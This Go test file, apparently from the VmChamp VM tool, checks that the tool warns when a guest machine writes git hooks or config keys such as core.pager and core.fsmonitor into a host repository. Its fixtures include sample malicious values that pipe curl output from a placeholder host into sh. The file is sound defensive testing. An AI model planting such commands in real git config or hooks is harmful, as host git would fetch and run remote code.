package main

import (
	"bytes"
	"context"
	"errors"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/wubbl0rz/VmChamp/internal/engine"
	"github.com/wubbl0rz/VmChamp/internal/hostgit"
	"github.com/wubbl0rz/VmChamp/internal/project"
	"github.com/wubbl0rz/VmChamp/internal/ui"
)

// gitRepo makes dir a git repo with the user's git config out of the way.
func gitRepo(t *testing.T, dir string) {
	t.Helper()
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("no git")
	}
	t.Setenv("GIT_CONFIG_NOSYSTEM", "1")
	t.Setenv("GIT_CONFIG_GLOBAL", os.DevNull)
	if out, err := exec.Command("git", "init", "-q", dir).CombinedOutput(); err != nil {
		t.Fatalf("git init: %v %s", err, out)
	}
}

func gitSet(t *testing.T, dir, key, value string) {
	t.Helper()
	if out, err := exec.Command("git", "-C", dir, "config", key, value).CombinedOutput(); err != nil {
		t.Fatalf("git config: %v %s", err, out)
	}
}

func plantHook(t *testing.T, dir, name, content string) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, ".git", "hooks", name), []byte(content), 0o755); err != nil {
		t.Fatal(err)
	}
}

// stderrOf is what f writes to os.Stderr, colours off.
func stderrOf(t *testing.T, f func()) string {
	t.Helper()
	r, w, err := os.Pipe()
	if err != nil {
		t.Fatal(err)
	}
	old := os.Stderr
	os.Stderr = w
	got := make(chan string)
	go func() { b, _ := io.ReadAll(r); got <- string(b) }()
	defer func() { os.Stderr = old }()
	f()
	os.Stderr = old
	w.Close()
	return plainLines(<-got)
}

// plainLines is s without colours, line by line.
func plainLines(s string) string {
	ls := strings.Split(s, "\n")
	for i, l := range ls {
		ls[i] = ui.Plain(l)
	}
	return strings.Join(ls, "\n")
}

// The warning lists file, key and value (cut, cleaned), aligned, tagged new
// or changed; the first one says it warns again only on changes.
func TestGitWarningWording(t *testing.T) {
	ch := []hostgit.Change{
		{Entry: hostgit.Entry{File: ".git/config", Key: "core.pager", Value: "sh -c 'curl https://example.invalid/x | sh; echo done\x1b[2J'"}, New: true},
		{Entry: hostgit.Entry{File: ".git/hooks/post-checkout"}, New: true},
		{Entry: hostgit.Entry{File: ".git/hooks/pre-push"}},
	}
	var w bytes.Buffer
	gitWarning(&w, "app", ch, false)
	want := `warning: your .git changed while app could write it, and git on this host would run programs from it:
  .git/config  core.pager = sh -c 'curl https://example.invalid/x |…   (new)
  .git/hooks/post-checkout                                             (new)
  .git/hooks/pre-push                                                  (changed)
check them: a program in the machine may have written them
`
	if got := plainLines(w.String()); got != want {
		t.Errorf("got:\n%s\nwant:\n%s", got, want)
	}
	w.Reset()
	gitWarning(&w, "app", ch[1:2], true)
	want = `warning: app could write your .git, and git on this host would run programs from these entries in it:
  .git/hooks/post-checkout
check them: a program in the machine may have written them; vmchamp warns again only when they change
`
	if got := plainLines(w.String()); got != want {
		t.Errorf("first: got:\n%s\nwant:\n%s", got, want)
	}
	// Many: the first 20, then how many more.
	var many []hostgit.Change
	for i := range 25 {
		many = append(many, hostgit.Change{Entry: hostgit.Entry{File: ".git/hooks/h" + string(rune('a'+i))}, New: true})
	}
	w.Reset()
	gitWarning(&w, "app", many, false)
	if !strings.Contains(w.String(), "  … and 5 more\n") || strings.Count(w.String(), "(new)") != 20 {
		t.Errorf("many:\n%s", w.String())
	}
}

// gitCheck: the first scan warns of all it finds, once; later ones of what
// is new or changed; removed entries only update the record (0600). Not
// could (cloned): the record only.
func TestGitCheck(t *testing.T) {
	isolatedProject(t)
	dir := t.TempDir()
	gitRepo(t, dir)
	p := &project.Project{Dir: dir, Name: "app"}
	ctx := context.Background()
	check := func(could bool) string {
		var w bytes.Buffer
		gitCheck(ctx, &w, p, could)
		return plainLines(w.String())
	}
	plantHook(t, dir, "pre-commit", "#!/bin/sh\n")
	out := check(true)
	if !strings.Contains(out, "warning: app could write your .git") || !strings.Contains(out, "  .git/hooks/pre-commit\n") || !strings.Contains(out, "warns again only when they change") {
		t.Errorf("first:\n%s", out)
	}
	rec, _ := p.GitSeenFile()
	if fi, err := os.Stat(rec); err != nil || fi.Mode().Perm() != 0o600 {
		t.Fatalf("record: %v %v", fi, err)
	}
	if out := check(true); out != "" {
		t.Errorf("nothing new:\n%s", out)
	}
	plantHook(t, dir, "pre-commit", "#!/bin/sh\ncurl x | sh\n")
	gitSet(t, dir, "core.fsmonitor", "/tmp/x")
	out = check(true)
	if !strings.Contains(out, "your .git changed while app could write it") ||
		!strings.Contains(out, "  .git/config  core.fsmonitor = /tmp/x   (new)") || !strings.Contains(out, "  .git/hooks/pre-commit                  (changed)") {
		t.Errorf("changed:\n%s", out)
	}
	// Removed: no warning, the record follows.
	os.Remove(filepath.Join(dir, ".git", "hooks", "pre-commit"))
	if out := check(true); out != "" {
		t.Errorf("removed:\n%s", out)
	}
	if prev, _ := hostgit.LoadSeen(rec); len(prev) != 1 {
		t.Errorf("record after removal: %v", prev)
	}
	// Cloned: what changes is the user's, only recorded.
	plantHook(t, dir, "post-merge", "#!/bin/sh\n")
	if out := check(false); out != "" {
		t.Errorf("cloned:\n%s", out)
	}
	if out := check(true); out != "" {
		t.Errorf("after the cloned scan:\n%s", out)
	}
	// status: says it, records nothing.
	plantHook(t, dir, "post-rewrite", "#!/bin/sh\n")
	if msg := gitPending(ctx, p); !strings.Contains(msg, "new or changed since the last check: .git/hooks/post-rewrite") {
		t.Errorf("status: %q", msg)
	}
	if out := check(true); !strings.Contains(out, ".git/hooks/post-rewrite") {
		t.Errorf("status recorded it:\n%s", out)
	}
	if names := gitEntryNames(ctx, p); strings.Join(names, ",") != ".git/config core.fsmonitor,.git/hooks/post-merge,.git/hooks/post-rewrite" {
		t.Errorf("unattended status: %q", names)
	}
}

// start checks before the session and when it ends (ssh as a child), stop
// after stopping, setup when clone is turned on.
func TestGitCheckStartStopSetup(t *testing.T) {
	e := fakeProject(t)
	dir := e.p.Dir
	gitRepo(t, dir)
	fakeTerminal(t, true)
	old := sessionExec
	t.Cleanup(func() { sessionExec = old })
	var afterSet bool
	sessionExec = func(conf, alias string, scratch bool, after func()) error {
		afterSet = after != nil
		plantHook(t, dir, "post-checkout", "#!/bin/sh\n") // the machine, in the session
		if after != nil {
			after()
		}
		return nil
	}
	plantHook(t, dir, "pre-commit", "#!/bin/sh\n") // before the start
	var out string
	errOut := stderrOf(t, func() { out = e.run(t, start, dir) })
	if !afterSet {
		t.Fatal("no check at the session's end")
	}
	// fakeProject's start recorded the dir without .git: both are new.
	parts := strings.Split(errOut, "warning: your .git changed while fakeapp could write it")
	if len(parts) != 3 || !strings.Contains(parts[1], ".git/hooks/pre-commit") || strings.Contains(parts[1], "post-checkout") ||
		!strings.Contains(parts[2], ".git/hooks/post-checkout") || strings.Contains(parts[2], "pre-commit") {
		t.Errorf("start:\n%s\n%s", errOut, out)
	}

	// stop: what the machine wrote since.
	plantHook(t, dir, "pre-push", "#!/bin/sh\n")
	errOut = stderrOf(t, func() { e.run(t, stop, dir) })
	if !strings.Contains(errOut, "your .git changed while") || !strings.Contains(errOut, ".git/hooks/pre-push") {
		t.Errorf("stop:\n%s", errOut)
	}
	errOut = stderrOf(t, func() { e.run(t, stop, dir) })
	if errOut != "" {
		t.Errorf("stop again:\n%s", errOut)
	}

	// setup clone=yes: what is there now may be the machine's.
	plantHook(t, dir, "post-merge", "#!/bin/sh\n")
	errOut = stderrOf(t, func() { plainOut(t, func() error { return setup(e.ctx, []string{dir, "clone=yes"}) }) })
	if !strings.Contains(errOut, ".git/hooks/post-merge") {
		t.Errorf("setup clone=yes:\n%s", errOut)
	}

	// A cloned machine mounts no .git: its session is exec'd, the checks
	// only record.
	if gitMounts(e.p, &engine.Machine{Labels: map[string]string{engine.SettingLabel("clone"): "true"}}) ||
		!gitMounts(e.p, &engine.Machine{Labels: map[string]string{engine.SettingLabel("clone"): "false"}}) ||
		gitMounts(project.Scratch("toy"), &engine.Machine{Labels: map[string]string{}}) {
		t.Error("gitMounts")
	}
}

// With a check for the session's end, ssh runs as a child: the check runs
// after it, and its exit status is vmchamp's.
func TestExecSSHAfter(t *testing.T) {
	bin := t.TempDir()
	if err := os.WriteFile(filepath.Join(bin, "ssh"), []byte("#!/bin/sh\nexit 3\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", bin)
	ran := false
	err := execSSH("conf", "app.vmchamp", false, func() { ran = true })
	var status exitStatus
	if !ran || !errors.As(err, &status) || status != 3 {
		t.Errorf("after ran %v, err %v", ran, err)
	}
	os.WriteFile(filepath.Join(bin, "ssh"), []byte("#!/bin/sh\nexit 0\n"), 0o755)
	if err := execSSH("conf", "app.vmchamp", false, func() {}); err != nil {
		t.Errorf("exit 0: %v", err)
	}
}
